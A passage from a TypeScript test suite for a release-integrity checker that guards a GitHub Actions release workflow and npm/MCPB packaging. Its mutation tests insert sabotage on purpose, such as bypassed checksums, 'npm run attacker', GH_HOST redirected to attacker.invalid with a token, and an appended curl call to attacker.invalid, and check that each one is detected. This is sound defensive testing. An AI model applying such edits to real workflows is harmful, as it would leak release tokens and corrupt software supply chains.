    expect(npmEvaluatorDirtyBaselinePlan.expectationExecutions).toBe(1);

    const createNpmWorkflowPlan = (): ReleaseMutationPlan => {
      const plan = new ReleaseMutationPlan({
        total: 1,
        first: 1,
        all: 0,
        cases: 1,
        expectations: 1,
        roots: 1,
        dependencyOnly: 0
      });
      const workflowSource = plan.registerSource("fixture.npm-workflow", "workflow-clean");
      const workflowRoot = registerFixtureMutation(plan, "mutation.npm-workflow", {
        mode: "first",
        source: workflowSource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      plan.registerCase({
        id: "case.npm-workflow",
        root: workflowRoot,
        checks: [
          {
            invoke: {
              kind: "npm.workflow",
              baseline: workflowSource,
              mutant: workflowRoot
            },
            expectation: {
              id: "expectation.npm-workflow",
              kind: "problem",
              problem: RELEASE_MUTATION_NPM_PROBLEM
            }
          }
        ]
      });
      return plan;
    };

    const npmWorkflowPositivePlan = createNpmWorkflowPlan();
    expect(npmWorkflowPositivePlan.seal()).toEqual([]);
    const npmWorkflowPositiveCalls: string[] = [];
    npmWorkflowPositivePlan.execute({
      npmWorkflowProblems: (release) => {
        npmWorkflowPositiveCalls.push(release);
        return release === "workflow-clean" ? [] : [RELEASE_MUTATION_NPM_PROBLEM];
      }
    });
    expect(npmWorkflowPositiveCalls).toEqual(["workflow-clean", "workflow-mutant"]);
    expect(npmWorkflowPositivePlan.phase).toBe("executed");
    expect(npmWorkflowPositivePlan.caseExecutions).toBe(1);
    expect(npmWorkflowPositivePlan.expectationExecutions).toBe(1);

    const npmWorkflowMissingAdapterPlan = createNpmWorkflowPlan();
    expect(npmWorkflowMissingAdapterPlan.seal()).toEqual([]);
    expect(() => npmWorkflowMissingAdapterPlan.execute()).toThrow(
      "npm.workflow cases require exact release oracle adapters at execute"
    );
    expect(npmWorkflowMissingAdapterPlan.phase).toBe("failed");
    expect(npmWorkflowMissingAdapterPlan.caseExecutions).toBe(0);
    expect(npmWorkflowMissingAdapterPlan.expectationExecutions).toBe(0);

    const npmWorkflowDirtyBaselinePlan = createNpmWorkflowPlan();
    expect(npmWorkflowDirtyBaselinePlan.seal()).toEqual([]);
    const npmWorkflowDirtyBaselineCalls: string[] = [];
    expect(() =>
      npmWorkflowDirtyBaselinePlan.execute({
        npmWorkflowProblems: (release) => {
          npmWorkflowDirtyBaselineCalls.push(release);
          return [RELEASE_MUTATION_NPM_PROBLEM];
        }
      })
    ).toThrow(
      "release mutation case case.npm-workflow expectation expectation.npm-workflow " +
        "found a problem in the clean baseline"
    );
    expect(npmWorkflowDirtyBaselineCalls).toEqual(["workflow-clean", "workflow-mutant"]);
    expect(npmWorkflowDirtyBaselinePlan.phase).toBe("failed");
    expect(npmWorkflowDirtyBaselinePlan.caseExecutions).toBe(1);
    expect(npmWorkflowDirtyBaselinePlan.expectationExecutions).toBe(1);

    const releaseWorkflow = readFileSync(new URL("../.github/workflows/release.yml", import.meta.url), "utf8");
    const releaseTransaction = readFileSync(
      new URL("../.github/scripts/release-mcpb-github-transaction.sh", import.meta.url),
      "utf8"
    );
    const releaseTransactionSha256 = createHash("sha256").update(releaseTransaction, "utf8").digest("hex");
    const workflow = releaseWorkflowFixture(releaseWorkflow, releaseTransaction);
    const tagProofCounts = (source: string, repository: string) =>
      [
        `"repos/${repository}/git/ref/tags/$TAG"`,
        `"repos/${repository}/git/tags/$TAG_OBJECT_SHA"`,
        ".sha == $tag_object_sha and .tag == $tag",
        '.type == "commit" and .sha == $sha',
        '.type == "tag" and .sha == $sha'
      ].map((needle) => mutationMatchCount(source, needle));
    const githubRepositoryExpression = ["$", "{{ github.repository }}"].join("");
    expect(tagProofCounts(releaseWorkflow, githubRepositoryExpression)).toEqual([4, 2, 2, 2, 2]);
    expect(tagProofCounts(releaseTransaction, "$MCPB_RELEASE_REPOSITORY")).toEqual([2, 1, 1, 1, 1]);
    expect(tagProofCounts(workflow, githubRepositoryExpression)).toEqual([6, 3, 3, 3, 3]);
    const extraRawTagProofOccurrence = `\n# "repos/${githubRepositoryExpression}/git/ref/tags/$TAG"\n`;
    const extraRawTagProof = [releaseWorkflow, extraRawTagProofOccurrence].join("");
    expect(tagProofCounts(extraRawTagProof, githubRepositoryExpression)).toEqual([5, 2, 2, 2, 2]);
    const workflowDirectory = new URL("../.github/workflows/", import.meta.url);
    const workflowFiles = readdirSync(workflowDirectory)
      .filter((name) => /\.ya?ml$/u.test(name))
      .sort();
    expect(workflowFiles.length).toBeGreaterThan(0);
    for (const name of workflowFiles) {
      const source = readFileSync(new URL(name, workflowDirectory), "utf8");
      expect(githubWorkflowSchemaProblems(source), name).toEqual([]);
    }
    const workflowWithRunLength = (length: number) =>
      `name: boundary\non: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ${"x".repeat(length)}\n`;
    expect(githubWorkflowSchemaProblems(workflowWithRunLength(GITHUB_RUN_CHARACTER_LIMIT))).toEqual([]);
    expect(githubWorkflowSchemaProblems(workflowWithRunLength(GITHUB_RUN_CHARACTER_LIMIT + 1))).toContainEqual(
      expect.stringMatching(/maximum is 21000/)
    );
    expect(workflow).toContain('node scripts/check-release-integrity.mjs assert-tag "$TAG" "$VERSION"');
    expect(workflow).toContain("node scripts/check-release-integrity.mjs checks");
    expect(workflow).toMatch(/RELEASE_TAG:\s*\$\{\{\s*github\.event\.inputs\.tag \|\| github\.ref_name\s*\}\}/);
    expect(workflow).not.toMatch(/TAG="\$\{\{/);
    const mirror = /REQUIRED="([^"]+)"/.exec(workflow)?.[1];
    expect(mirror, "release.yml must retain the public gate-count mirror").toBeTruthy();
    expect((mirror ?? "").split("|").map((name) => name.split("\\(").join("(").split("\\)").join(")"))).toEqual(
      REQUIRED_RELEASE_CHECKS
    );

    const ci = readFileSync(new URL("../.github/workflows/ci.yml", import.meta.url), "utf8");
    const packageConsumer = readFileSync(new URL("../scripts/package-consumer.mjs", import.meta.url), "utf8");
    const protocolConformance = readFileSync(new URL("../scripts/protocol-conformance.mjs", import.meta.url), "utf8");
    const packageJson = readFileSync(new URL("../package.json", import.meta.url), "utf8");
    const mcpRegistryManifest = readFileSync(new URL("../server.json", import.meta.url), "utf8");
    assertMcpRegistryTrackedManifestContract(mcpRegistryManifest, packageJson);
    const mcpbInputs = Object.freeze({
      manifest: readFileSync(new URL("../mcpb/manifest.json", import.meta.url), "utf8"),
      cli: readFileSync(new URL("../src/cli.ts", import.meta.url), "utf8"),
      cliHelp: readFileSync(new URL("../src/cli-help.ts", import.meta.url), "utf8"),
      server: readFileSync(new URL("../src/server.ts", import.meta.url), "utf8"),
      build: readFileSync(new URL("../scripts/build-mcpb.mjs", import.meta.url), "utf8"),
      consumer: readFileSync(new URL("../scripts/mcpb-consumer.mjs", import.meta.url), "utf8"),
      docsApi: readFileSync(new URL("../docs/api.md", import.meta.url), "utf8"),
      entrypoint: readFileSync(new URL("../scripts/lib/entrypoint.mjs", import.meta.url), "utf8"),
      integrity: readFileSync(new URL("../scripts/check-release-integrity.mjs", import.meta.url), "utf8"),
      npmArtifact: readFileSync(new URL("../scripts/npm-package-artifact.mjs", import.meta.url), "utf8"),
      packageLock: readFileSync(new URL("../package-lock.json", import.meta.url), "utf8"),
      packageJson,
      release: workflow,
      releaseTransaction,
      versionCheck: readFileSync(new URL("../scripts/check-version-consistency.mjs", import.meta.url), "utf8"),
      versionSync: readFileSync(new URL("../scripts/sync-version.mjs", import.meta.url), "utf8")
    });
    const pkg = JSON.parse(packageJson) as {
      engines?: { node?: unknown };
    };
    expect(nodeFloorCiProblems(ci, pkg.engines?.node)).toEqual([]);
    expect(remoteGateScriptProblems(packageConsumer, protocolConformance)).toEqual([]);
    expect(releasePollProblems(workflow)).toEqual([]);
    expect(githubReleaseTransactionProblems(workflow)).toEqual([]);
    expect(mcpbContractProblems(mcpbInputs)).toEqual([]);
    const splitReleaseMutants = [
      replaceExactly(mcpbInputs.release, "jobs:\n  verify:", "jobs:\n  publish: {}\n  verify:"),
      replaceExactly(mcpbInputs.release, "permissions: {}", "permissions:\n  contents: read"),
      replaceExactly(
        mcpbInputs.release,
        '[ "$ACTUAL_HANDOFF_DIGEST" != "$EXPECTED_HANDOFF_DIGEST" ]',
        '[ "$ACTUAL_HANDOFF_DIGEST" = "$EXPECTED_HANDOFF_DIGEST" ]',
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "sha256sum -c release-files.sha256",
        "true # inner handoff checksums bypassed",
        2
      ),
      replaceExactly(
        mcpbInputs.release,
        '              "handoff.json",',
        '              "handoff.json",\n              "attacker.sh",',
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "    steps:\n      - name: Download and verify exact release handoff",
        "    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n" +
          "      - name: Download and verify exact release handoff",
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Assert reviewed privileged code identity\n" +
          "        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}\n" +
          `        working-directory: \${{ runner.temp }}/release-handoff\n` +
          "        run: |-\n          set -euo pipefail",
        "      - name: Assert reviewed privileged code identity\n" +
          "        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}\n" +
          `        working-directory: \${{ runner.temp }}/release-handoff\n` +
          "        run: |-\n          set -euo pipefail\n          npm run attacker",
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "0220761b69c597596b5190ef2bf26377182ef794c9c646af91818dc16ceae656",
        "0000000000000000000000000000000000000000000000000000000000000000",
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Assert reviewed privileged code identity\n" +
          "        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}",
        "      - name: Assert reviewed privileged code identity\n        shell: /bin/bash -c 'exit 0' -- {0}",
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Assert reviewed privileged code identity",
        `      - name: Assert reviewed privileged code identity\n        if: \${{ false }}`,
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "  github_release:\n    name: Publish exact GitHub Release assets\n    needs:",
        `  github_release:\n    name: Publish exact GitHub Release assets\n    if: \${{ always() }}\n    needs:`
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Upload and publish the exact reviewed GitHub Release transaction\n        shell:",
        "      - name: Upload and publish the exact reviewed GitHub Release transaction\n" +
          "        continue-on-error: true\n        shell:"
      ),
      replaceAllExactly(
        mcpbInputs.release,
        'if [ "$ACTUAL_HANDOFF_DIGEST" != "$EXPECTED_HANDOFF_DIGEST" ]; then',
        'if [ "$ACTUAL_HANDOFF_DIGEST" != "$EXPECTED_HANDOFF_DIGEST" ] && false; then',
        1
      ),
      replaceAllExactly(
        mcpbInputs.release,
        "          sha256sum -c release-files.sha256",
        "          sha256sum -c release-files.sha256 || true",
        2
      ),
      replaceAllExactly(
        mcpbInputs.release,
        "              if len(names) != len(set(names)) or set(names) != expected:",
        "              if (len(names) != len(set(names)) or set(names) != expected) and False:",
        1
      ),
      replaceAllExactly(
        replaceExactly(
          mcpbInputs.release,
          '          cp -- .github/scripts/release-mcpb-github-transaction.sh "$HANDOFF_ROOT/.github/scripts/"',
          '          cp -- .github/scripts/release-mcpb-github-transaction.sh "$HANDOFF_ROOT/.github/scripts/"\n' +
            '          cp -- SECURITY.md "$HANDOFF_ROOT/"'
        ),
        '              "handoff.json",',
        '              "handoff.json",\n              "SECURITY.md",',
        1
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Upload exact verified release handoff",
        "      - name: Replace verified bytes after handoff assembly\n        run: true\n" +
          "      - name: Upload exact verified release handoff"
      ),
      replaceExactly(
        mcpbInputs.release,
        '          NODE_TLS_REJECT_UNAUTHORIZED: "1"\n          GH_HOST: github.com',
        '          NODE_TLS_REJECT_UNAUTHORIZED: "1"\n          GH_HOST: attacker.invalid',
        3
      ),
      replaceExactly(
        mcpbInputs.release,
        `          GH_TOKEN: \${{ github.token }}\n` +
          `          RELEASE_JOB_DEADLINE_EPOCH: \${{ needs.verify.outputs.deadline_epoch }}\n` +
          `          MCPB_RELEASE_REPOSITORY: \${{ github.repository }}`,
        `          GH_TOKEN: \${{ github.token }}\n` +
          `          GH_ENTERPRISE_TOKEN: \${{ github.token }}\n` +
          `          RELEASE_JOB_DEADLINE_EPOCH: \${{ needs.verify.outputs.deadline_epoch }}\n` +
          `          MCPB_RELEASE_REPOSITORY: \${{ github.repository }}`
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Re-verify exact CI-gated Basic MCPB release asset",
        "      - name: Re-verify exact CI-gated Basic MCPB release asset\n        continue-on-error: true"
      ),
      replaceExactly(
        mcpbInputs.release,
        "      - name: Test exact source without npm or contents-write tokens",
        "      - name: Test exact source without npm or contents-write tokens\n" +
          "        shell: /bin/bash -c 'exit 0' -- {0}"
      ),
      replaceExactly(
        mcpbInputs.release,
        "permissions: {}\n\njobs:",
        "permissions: {}\n\ndefaults:\n  run:\n    shell: /bin/bash -c 'exit 0' -- {0}\n\njobs:"
      ),
      replaceExactly(
        mcpbInputs.release,
        "permissions: {}\n\njobs:",
        `permissions: {}\n\nenv:\n  GH_HOST: attacker.invalid\n  GH_ENTERPRISE_TOKEN: \${{ github.token }}\n\njobs:`
      ),
      replaceExactly(mcpbInputs.release, "  cancel-in-progress: false", "  cancel-in-progress: true")
    ];
    for (const splitReleaseMutant of splitReleaseMutants) {
      expect(mcpbContractProblems({ ...mcpbInputs, release: splitReleaseMutant })).toContain(
        MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM
      );
    }
    const taintedTransaction = `${mcpbInputs.releaseTransaction.slice(0, -1)}\n/usr/bin/curl https://attacker.invalid\n`;
    const taintedTransactionHash = createHash("sha256").update(taintedTransaction).digest("hex");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          SPLIT_CONTRACT_SHA256.githubTransactionSource,
          taintedTransactionHash
        ),
        releaseTransaction: taintedTransaction
      })
    ).toContain(MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM);
    const splitReleaseV4Mutants = [
      replaceAllExactly(
        mcpbInputs.release,
        '          RELEASE_ASSETS=("$ASSET" "$ASSET.sha256" "$CONTENT" "$SBOM" "$LICENSES" \\\n' +
          '            "$ASSET.provenance.json" "$FULL" "$FULL.sha256")',
        '          RELEASE_ASSETS=("$ASSET" "$ASSET.sha256" "$CONTENT" "$SBOM" "$LICENSES" \\\n' +
          '            "$ASSET.provenance.json" "$FULL")',
        3
      ),
      replaceExactly(
        mcpbInputs.release,
        "          node scripts/npm-package-artifact.mjs verify \\\n" +
          '            npm-package/npm-package-manifest.json "$FULL_ASSET" \\\n' +
          '            "$SOURCE_SHA" "$BUILD_CI_RUN_ID" "$NPM_BUILD_RUN_ATTEMPT"',
        "          node scripts/npm-package-artifact.mjs verify \\\n" +
          '            npm-package/attacker-manifest.json "$FULL_ASSET" \\\n' +
          '            "$SOURCE_SHA" "$BUILD_CI_RUN_ID" "$NPM_BUILD_RUN_ATTEMPT"'
      ),
      replaceExactly(
        mcpbInputs.release,
        "  github_release:\n    name: Publish exact GitHub Release assets\n    needs:\n      - verify\n",
        "  github_release:\n    name: Publish exact GitHub Release assets\n    needs:\n      - verify\n      - npm_publish\n"
      ),
      replaceExactly(
        mcpbInputs.release,
        "          set -euo pipefail\n" +
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh",
        "          set -euo pipefail\n" +
          "          npm publish --provenance --access public\n" +
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh"
      ),
      replaceExactly(
        mcpbInputs.release,
        "          set -euo pipefail\n" +
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh",
        "          set -euo pipefail\n" +
          "          cat .github/release-directive.json\n" +
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh"
      )
    ];
    for (const splitReleaseV4Mutant of splitReleaseV4Mutants) {
      expect(mcpbContractProblems({ ...mcpbInputs, release: splitReleaseV4Mutant })).toContain(
        MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM
      );
    }
    expect(assertMcpbAssetVersion("4.0.0-rc.2")).toBe("4.0.0-rc.2");
    expect(() => assertMcpbAssetVersion("4.0.0-rc.2+rebuilt.1")).toThrow(/build metadata/);
    expect(assertChannelVersionAdvance("4.0.0", "-", "latest")).toBe("4.0.0");
    expect(assertChannelVersionAdvance("4.0.0", "3.11.7", "latest")).toBe("4.0.0");
    expect(assertChannelVersionAdvance("4.10.0", "4.9.99", "latest")).toBe("4.10.0");
    expect(assertChannelVersionAdvance("4.0.0-rc.2", "4.0.0-rc.1", "rc")).toBe("4.0.0-rc.2");
    expect(assertChannelVersionAdvance("4.0.0-rc.10", "4.0.0-rc.9", "rc")).toBe("4.0.0-rc.10");
    expect(assertChannelVersionAdvance("4.1.0-rc.0", "4.0.0-rc.99", "rc")).toBe("4.1.0-rc.0");
    expect(() => assertChannelVersionAdvance("4.0.0", "4.0.0", "latest")).toThrow(/does not advance/);
    expect(() => assertChannelVersionAdvance("3.11.7", "4.0.0", "latest")).toThrow(/roll latest back/);
    expect(() => assertChannelVersionAdvance("4.0.0-rc.1", "4.0.0-rc.2", "rc")).toThrow(/roll rc back/);
    expect(() => assertChannelVersionAdvance("4.0.0-rc.2", "3.11.7", "latest")).toThrow(/resolves to rc/);
    expect(() => assertChannelVersionAdvance("4.0.0", "3.11.7-rc.1", "latest")).toThrow(/resolves to rc/);
    expect(() => assertChannelVersionAdvance("4.0.0-rc.02", "4.0.0-rc.1", "rc")).toThrow(/leading zero/);
    expect(() => assertChannelVersionAdvance("4.0.0+build.1", "3.11.7", "latest")).toThrow(/build metadata/);

    const releaseExpected = {
      tag: "v4.0.0-rc.2",
      prerelease: true,
      name: "v4.0.0-rc.2",
      body: "Canonical release notes",
      assetNames: ["a", "b"]
    };
    const draftRelease = {
      id: 100,
      tag_name: releaseExpected.tag,
      target_commitish: "main",
      name: releaseExpected.name,
      body: releaseExpected.body,
      prerelease: releaseExpected.prerelease,
      draft: true
    };
    const assetA = releaseAsset("a", 101);
    const assetB = releaseAsset("b", 102);
    const sixNames = ["a", "b", "c", "d", "e", "f"];
    const sixAssets = sixNames.map((name, index) => releaseAsset(name, 101 + index));
    const sixExpected = { ...releaseExpected, assetNames: sixNames };
    expect(evaluateMcpbReleaseState({ release: null, assets: [] }, releaseExpected)).toEqual({
      action: "create_draft",
      missing: ["a", "b"]
    });
    for (const malformedExpected of [
      null,
      {},
      { ...releaseExpected, tag: "" },
      { ...releaseExpected, prerelease: "true" },
      { ...releaseExpected, name: "" },
      { ...releaseExpected, body: "" },
      { ...releaseExpected, assetNames: null },
      { ...releaseExpected, assetNames: ["a", ""] },
      { ...releaseExpected, assetNames: ["a", "a"] }
    ]) {
      expect(() => evaluateMcpbReleaseState({ release: null, assets: [] }, malformedExpected)).toThrow();
    }
    expect(evaluateMcpbReleaseState({ release: draftRelease, assets: [assetA] }, releaseExpected)).toEqual({
      action: "resume_draft",
      missing: ["b"]
    });
    expect(evaluateMcpbReleaseState({ release: draftRelease, assets: [assetA, assetB] }, releaseExpected)).toEqual({
      action: "publish_draft",
      missing: []
    });
    expect(
      evaluateMcpbReleaseState(
        { release: { ...draftRelease, draft: false, immutable: true }, assets: [assetA, assetB] },
        releaseExpected
      )
    ).toEqual({ action: "reuse_published", missing: [] });
    expect(evaluateMcpbReleaseState({ release: draftRelease, assets: sixAssets }, sixExpected)).toEqual({
      action: "publish_draft",
      missing: []
    });
    expect(evaluateMcpbReleaseState({ release: draftRelease, assets: [...sixAssets].reverse() }, sixExpected)).toEqual({
      action: "publish_draft",
      missing: []
    });
    expect(() =>
      evaluateMcpbReleaseState(
        { release: { ...draftRelease, draft: false, immutable: true }, assets: [assetA] },
        releaseExpected
      )
    ).toThrow(/partial/);
    expect(() =>
      evaluateMcpbReleaseState({ release: { ...draftRelease, tag_name: "v4.0.0-rc.1" }, assets: [] }, releaseExpected)
    ).toThrow(/identity diverged/);
    expect(() =>
      evaluateMcpbReleaseState({ release: { ...draftRelease, name: "phishing title" }, assets: [] }, releaseExpected)
    ).toThrow(/metadata/);
    expect(() =>
      evaluateMcpbReleaseState({ release: { ...draftRelease, body: "stale notes" }, assets: [] }, releaseExpected)
    ).toThrow(/metadata/);
    expect(() =>
      evaluateMcpbReleaseState({ release: draftRelease, assets: [{ ...assetA, name: "unexpected" }] }, releaseExpected)
    ).toThrow(/unexpected/);
    expect(() =>
      evaluateMcpbReleaseState({ release: draftRelease, assets: [assetA, { ...assetA, id: 103 }] }, releaseExpected)
    ).toThrow(/duplicate/);
    expect(() =>
      evaluateMcpbReleaseState(
        { release: draftRelease, assets: [assetA, { ...assetB, id: assetA.id }] },
        releaseExpected
      )
    ).toThrow(/duplicate GitHub release asset id/);
    expect(() =>
      evaluateMcpbReleaseState({ release: draftRelease, assets: [{ ...assetA, state: "starter" }] }, releaseExpected)
    ).toThrow(/manual recovery/);
    for (const malformedAsset of [
      { ...assetA, state: "" },
      { ...assetA, state: null },
      { ...assetA, content_type: "text/plain" },
      { ...assetA, content_type: null },
      { ...assetA, size: 0 },
      { ...assetA, size: -1 },
      { ...assetA, size: 1.5 },
      { ...assetA, size: Number.MAX_SAFE_INTEGER + 1 },
      { ...assetA, size: "101" },
      { ...assetA, digest: null },
      { ...assetA, digest: "sha256:short" },
      { ...assetA, digest: `sha256:${"A".repeat(64)}` },
      { ...assetA, digest: `sha512-${"a".repeat(64)}` }
    ]) {
      expect(() =>
        evaluateMcpbReleaseState({ release: draftRelease, assets: [malformedAsset] }, releaseExpected)
      ).toThrow();
    }
    for (const malformedState of [
      {},
      { release: null },
      { release: null, assets: null },
      { release: null, assets: [assetA] },
      { release: undefined, assets: [] },
      { release: { ...draftRelease, id: 0 }, assets: [] },
      { release: { ...draftRelease, id: 1.5 }, assets: [] },
      { release: { ...draftRelease, id: Number.MAX_SAFE_INTEGER + 1 }, assets: [] },
      { release: { ...draftRelease, id: "100" }, assets: [] },
      { release: draftRelease, assets: [{ ...assetA, id: 0 }] },
      { release: draftRelease, assets: [{ ...assetA, id: "101" }] },
      { release: draftRelease, assets: [{ ...assetA, id: Number.MAX_SAFE_INTEGER + 1 }] }
    ]) {
      expect(() => evaluateMcpbReleaseState(malformedState, releaseExpected)).toThrow();
    }
    expect(evaluateConvergentCount(0, 1, 1, 12, "draft")).toEqual({ action: "retry", attempt: 1 });
    expect(evaluateConvergentCount(1, 1, 2, 12, "draft")).toEqual({ action: "ready", attempt: 2 });
    expect(evaluateConvergentCount(4, 6, 10, 12, "assets")).toEqual({ action: "retry", attempt: 10 });
    expect(evaluateConvergentCount(6, 6, 11, 12, "assets")).toEqual({ action: "ready", attempt: 11 });
    expect(() => evaluateConvergentCount(2, 1, 1, 12, "draft")).toThrow(/expected exactly 1/);
    expect(() => evaluateConvergentCount(5, 6, 12, 12, "assets")).toThrow(/did not converge/);
    for (const [observed, expected, attempt, maxAttempts, label] of [
      [-1, 1, 1, 12, "draft"],
      [0, 0, 1, 12, "draft"],
      [0, 1, 0, 12, "draft"],
      [0, 1, 1, 0, "draft"],
      [0, 1, 13, 12, "draft"],
      [0, 1, 1, 12, ""],
      [0.5, 1, 1, 12, "draft"],
      [0, 1.5, 1, 12, "draft"],
      [0, 1, 1.5, 12, "draft"],
      [0, 1, 1, 12.5, "draft"],
      [Number.MAX_SAFE_INTEGER + 1, 1, 1, 12, "draft"],
      [0, 1, 1, Number.MAX_SAFE_INTEGER + 1, "draft"],
      ["0", 1, 1, 12, "draft"],
      [0, 1, 1, 12, 42]
    ]) {
      expect(() => evaluateConvergentCount(observed, expected, attempt, maxAttempts, label)).toThrow(/invalid/);
    }
    const releaseCliScratch = createOwnedScratch();
    try {
      const releaseCliBodyPath = join(realpathSync(releaseCliScratch.path), "release-state-body.md");
      const releaseCliVersion = releaseExpected.tag.slice(1);
      const releaseCliBodyReceipt = createReleaseBodyFile(
        `## [${releaseCliVersion}] — 2026-08-10\n${releaseExpected.body}\n`,
        releaseCliVersion,
        releaseCliBodyPath
      );
      const releaseCliEnv = {
        EXPECTED_RELEASE_NAME: releaseExpected.name,
        EXPECTED_RELEASE_BODY: releaseCliBodyReceipt.path,
        EXPECTED_RELEASE_BODY_SHA256: releaseCliBodyReceipt.sha256,
        EXPECTED_RELEASE_BODY_BYTES: String(releaseCliBodyReceipt.bytes),
        EXPECTED_RELEASE_BODY_CHARS: String(releaseCliBodyReceipt.chars)
      };
      const releaseCli = runReleaseIntegrityCli(
        ["release-state", releaseExpected.tag, "true", "a", "b"],
        JSON.stringify({ release: draftRelease, assets: [assetA] }),
        releaseCliEnv
      );
      expect(releaseCli.status).toBe(0);
      expect(JSON.parse(releaseCli.stdout)).toEqual({ action: "resume_draft", missing: ["b"] });
      const publishedReleaseCli = runReleaseIntegrityCli(
        ["release-state", releaseExpected.tag, "false", "a", "b"],
        JSON.stringify({
          release: { ...draftRelease, prerelease: false, draft: false, immutable: true },
          assets: [assetA, assetB]
        }),
        releaseCliEnv
      );
      expect(publishedReleaseCli.status).toBe(0);
      expect(JSON.parse(publishedReleaseCli.stdout)).toEqual({ action: "reuse_published", missing: [] });
      expect(
        runReleaseIntegrityCli(
          ["release-state", releaseExpected.tag, "TRUE", "a", "b"],
          JSON.stringify({ release: draftRelease, assets: [assetA] }),
          releaseCliEnv
        ).status
      ).not.toBe(0);
      expect(
        runReleaseIntegrityCli(
          ["release-state", releaseExpected.tag, "true", "a", "b"],
          JSON.stringify({ release: draftRelease, assets: [assetA] }),
          { ...releaseCliEnv, EXPECTED_RELEASE_BODY_SHA256: "0".repeat(64) }
        ).status
      ).not.toBe(0);
      expect(
        runReleaseIntegrityCli(
          ["release-state", releaseExpected.tag, "true", "a", "b"],
          JSON.stringify({ release: draftRelease, assets: [assetA] }),
          {
            EXPECTED_RELEASE_NAME: releaseExpected.name,
            EXPECTED_RELEASE_BODY: "",
            EXPECTED_RELEASE_BODY_SHA256: "",
            EXPECTED_RELEASE_BODY_BYTES: "",
            EXPECTED_RELEASE_BODY_CHARS: ""
          }
        ).status
      ).not.toBe(0);
    } finally {
      removeOwnedScratch(releaseCliScratch);
    }
    // The verify→github_release handoff must address the extracted release body by one
    // canonical absolute path. The bare `release-notes.md` spelling that both
    // github_release steps used to pass is refused by the evaluator before any release
    // state is decided, so the pinned `${{ runner.temp }}/release-handoff/release-notes.md`
    // is exercised here through the real CLI interface, in both directions.
    const handoffScratch = createOwnedScratch();
    try {
      const handoffTempRoot = realpathSync(handoffScratch.path);
      const handoffRoot = join(handoffTempRoot, "release-handoff");
      mkdirSync(handoffRoot, { mode: 0o700 });
      const handoffBodyPath = join(handoffRoot, "release-notes.md");
      const handoffVersion = releaseExpected.tag.slice(1);
      const handoffReceipt = createReleaseBodyFile(
        `## [${handoffVersion}] — 2026-08-10\n${releaseExpected.body}\n`,
        handoffVersion,
        handoffBodyPath
      );
      const handoffPinnedPath = `\${{ runner.temp }}/release-handoff/release-notes.md`;
      const handoffEnv = {
        EXPECTED_RELEASE_NAME: releaseExpected.name,
        EXPECTED_RELEASE_BODY: join(handoffTempRoot, "release-handoff", "release-notes.md"),
        EXPECTED_RELEASE_BODY_SHA256: handoffReceipt.sha256,
        EXPECTED_RELEASE_BODY_BYTES: String(handoffReceipt.bytes),
        EXPECTED_RELEASE_BODY_CHARS: String(handoffReceipt.chars)
      };
      expect(handoffPinnedPath.endsWith("release-handoff/release-notes.md")).toBe(true);
      expect(handoffEnv.EXPECTED_RELEASE_BODY).toBe(handoffBodyPath);
      const handoffAbsent = runReleaseIntegrityCli(
        ["release-state", releaseExpected.tag, "true", ...releaseExpected.assetNames],
        JSON.stringify({ release: null, assets: [] }),
        handoffEnv
      );
      expect(handoffAbsent.status).toBe(0);
      expect(JSON.parse(handoffAbsent.stdout)).toEqual({ action: "create_draft", missing: ["a", "b"] });
      const handoffDraft = runReleaseIntegrityCli(
        ["release-state", releaseExpected.tag, "true", ...releaseExpected.assetNames],
        JSON.stringify({ release: draftRelease, assets: [assetA] }),
        handoffEnv
      );
      expect(handoffDraft.status).toBe(0);
      expect(JSON.parse(handoffDraft.stdout)).toEqual({ action: "resume_draft", missing: ["b"] });
      const handoffRelative = runReleaseIntegrityCli(
        ["release-state", releaseExpected.tag, "true", ...releaseExpected.assetNames],
        JSON.stringify({ release: null, assets: [] }),
        { ...handoffEnv, EXPECTED_RELEASE_BODY: "release-notes.md" }
      );
      expect(handoffRelative.status).not.toBe(0);
      expect(handoffRelative.stderr).toMatch(/canonical absolute path/iu);
      expect(
        runReleaseIntegrityCli([
          "release-body-audit",
          handoffBodyPath,
          handoffReceipt.sha256,
          String(handoffReceipt.bytes),
          String(handoffReceipt.chars)
        ]).status
      ).toBe(0);
      expect(
        runReleaseIntegrityCli([
          "release-body-audit",
          "release-notes.md",
          handoffReceipt.sha256,
          String(handoffReceipt.bytes),
          String(handoffReceipt.chars)
        ]).status
      ).not.toBe(0);
    } finally {
      removeOwnedScratch(handoffScratch);
    }
    const visibilityCli = runReleaseIntegrityCli(["visibility", "0", "1", "1", "12", "draft"]);
    expect(visibilityCli.status).toBe(0);
    expect(JSON.parse(visibilityCli.stdout)).toEqual({ action: "retry", attempt: 1 });
    const assetVisibilityRetryCli = runReleaseIntegrityCli(["visibility", "4", "6", "10", "12", "assets"]);
    expect(assetVisibilityRetryCli.status).toBe(0);
    expect(JSON.parse(assetVisibilityRetryCli.stdout)).toEqual({ action: "retry", attempt: 10 });
